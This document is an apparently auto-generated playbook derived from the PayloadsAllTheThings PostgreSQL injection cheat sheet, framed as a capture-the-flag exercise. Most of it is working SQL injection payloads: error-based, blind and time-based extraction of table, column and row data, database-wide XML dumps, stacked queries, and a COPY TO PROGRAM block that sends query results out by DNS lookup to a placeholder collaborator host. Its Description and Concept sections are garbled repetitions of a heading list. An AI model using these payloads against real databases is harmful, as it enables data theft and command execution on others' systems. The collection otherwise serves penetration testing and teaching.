# PostgreSQL Injection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-45D9F4D938A83680`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: SQL Injection/PostgreSQL Injection.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/SQL%20Injection/PostgreSQL%20Injection.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

PostgreSQL Comments PostgreSQL Enumeration PostgreSQL Methodology PostgreSQL Error Based PostgreSQL XML Helpers PostgreSQL Blind PostgreSQL Blind With Substring Equivalent PostgreSQL Time Based PostgreSQL Out of Band PostgreSQL Stacked Query PostgreSQL File Manipulation PostgreSQL File Read PostgreSQL File Write PostgreSQL Command Execution Using COPY TO/FROM PROGRAM Using libc.so.6 PostgreSQL WAF Bypass Alternative to Quotes PostgreSQL Privileges PostgreSQL List Privileges PostgreSQL Superuser Role References

## Concept

PostgreSQL Comments PostgreSQL Enumeration PostgreSQL Methodology PostgreSQL Error Based PostgreSQL XML Helpers PostgreSQL Blind PostgreSQL Blind With Substring Equivalent PostgreSQL Time Based PostgreSQL Out of Band PostgreSQL Stacked Query PostgreSQL File Manipulation PostgreSQL File Read PostgreSQL File Write PostgreSQL Command Execution Using COPY TO/FROM PROGRAM Using libc.so.6 PostgreSQL WAF Bypass Alternative to Quotes PostgreSQL Privileges PostgreSQL List Privileges PostgreSQL Superuser Role References

## Objective

Reproduce the documented solution for PostgreSQL Injection and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- PostgreSQL Error Based
- PostgreSQL Error Based (command 2)
- PostgreSQL XML Helpers
- PostgreSQL XML Helpers (command 2)

## Tools

burpsuite, netcat, strings, file, nslookup

## Phases

### analysis: PostgreSQL Error Based

Perform the documented PostgreSQL Error Based step.

Documented artifact:
CAST(chr(126)||VERSION()||chr(126) AS NUMERIC)
CAST(chr(126)||(SELECT table_name FROM information_schema.tables LIMIT 1 offset data_offset)||chr(126) AS NUMERIC)--
CAST(chr(126)||(SELECT column_name FROM information_schema.columns WHERE table_name='data_table' LIMIT 1 OFFSET data_offset)||chr(126) AS NUMERIC)--
CAST(chr(126)||(SELECT data_column FROM data_table LIMIT 1 offset data_offset)||chr(126) AS NUMERIC)

### analysis: PostgreSQL Error Based (command 2)

Perform the documented PostgreSQL Error Based step.

Documented artifact:
' and 1=cast((SELECT concat('DATABASE: ',current_database())) as int) and '1'='1
' and 1=cast((SELECT table_name FROM information_schema.tables LIMIT 1 OFFSET data_offset) as int) and '1'='1
' and 1=cast((SELECT column_name FROM information_schema.columns WHERE table_name='data_table' LIMIT 1 OFFSET data_offset) as int) and '1'='1
' and 1=cast((SELECT data_column FROM data_table LIMIT 1 OFFSET data_offset) as int) and '1'='1

### analysis: PostgreSQL XML Helpers

The query_to_xml above returns all the results of the specified query as a single result. Chain this with the PostgreSQL Error Based technique to exfiltrate data without having to worry about LIMITing your query to one result. Note, with the above queries, the output needs to be assembled in memory. For larger databases, this might cause a slow down or denial of service condition.

Documented artifact:
SELECT query_to_xml('select * from pg_user',true,true,''); -- returns all the results as a single xml row

**Expected:** returns all the results of the specified query as a single result.

### analysis: PostgreSQL XML Helpers (command 2)

The query_to_xml above returns all the results of the specified query as a single result. Chain this with the PostgreSQL Error Based technique to exfiltrate data without having to worry about LIMITing your query to one result. Note, with the above queries, the output needs to be assembled in memory. For larger databases, this might cause a slow down or denial of service condition.

Documented artifact:
SELECT database_to_xml(true,true,''); -- dump the current database to XML
SELECT database_to_xmlschema(true,true,''); -- dump the current db to an XML schema

**Expected:** returns all the results of the specified query as a single result.

### analysis: PostgreSQL Blind With Substring Equivalent

Examples:

Documented artifact:
' and substr(version(),1,10) = 'PostgreSQL' and '1  -- TRUE
' and substr(version(),1,10) = 'PostgreXXX' and '1  -- FALSE

### analysis: Identify Time Based

Perform the documented Identify Time Based step.

Documented artifact:
select 1 from pg_sleep(5)
;(select 1 from pg_sleep(5))
||(select 1 from pg_sleep(5))

### exfiltration: Database Dump Time Based

Perform the documented Database Dump Time Based step.

Documented artifact:
select case when substring(datname,1,1)='1' then pg_sleep(5) else pg_sleep(0) end from pg_database limit 1

### exfiltration: Table Dump Time Based

Perform the documented Table Dump Time Based step.

Documented artifact:
select case when substring(table_name,1,1)='a' then pg_sleep(5) else pg_sleep(0) end from information_schema.tables limit 1

### exfiltration: Columns Dump Time Based

Perform the documented Columns Dump Time Based step.

Documented artifact:
select case when substring(column,1,1)='1' then pg_sleep(5) else pg_sleep(0) end from table_name limit 1
select case when substring(column,1,1)='1' then pg_sleep(5) else pg_sleep(0) end from table_name where column_name='value' limit 1

### exfiltration: Columns Dump Time Based (command 2)

Perform the documented Columns Dump Time Based step.

Documented artifact:
AND 'RANDSTR'||PG_SLEEP(10)='RANDSTR'
AND [RANDNUM]=(SELECT [RANDNUM] FROM PG_SLEEP([SLEEPTIME]))
AND [RANDNUM]=(SELECT COUNT(*) FROM GENERATE_SERIES(1,[SLEEPTIME]000000))

### analysis: PostgreSQL Out of Band

Out-of-band SQL injections in PostgreSQL relies on the use of functions that can interact with the file system or network, such as COPY, lo_export, or functions from extensions that can perform network actions. The idea is to exploit the database to send data elsewhere, which the attacker can monitor and intercept.

Documented artifact:
declare c text;
declare p text;
begin
SELECT into p (SELECT YOUR-QUERY-HERE);
c := 'copy (SELECT '''') to program ''nslookup '||p||'.BURP-COLLABORATOR-SUBDOMAIN''';
execute c;
END;
$$ language plpgsql security definer;
SELECT f();

### analysis: PostgreSQL Stacked Query

Use a semi-colon ";" to add another query

Documented artifact:
SELECT 1;CREATE TABLE NOTSOSECURE (DATA VARCHAR(200));--

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `SQL Injection/PostgreSQL Injection.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/SQL%20Injection/PostgreSQL%20Injection.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
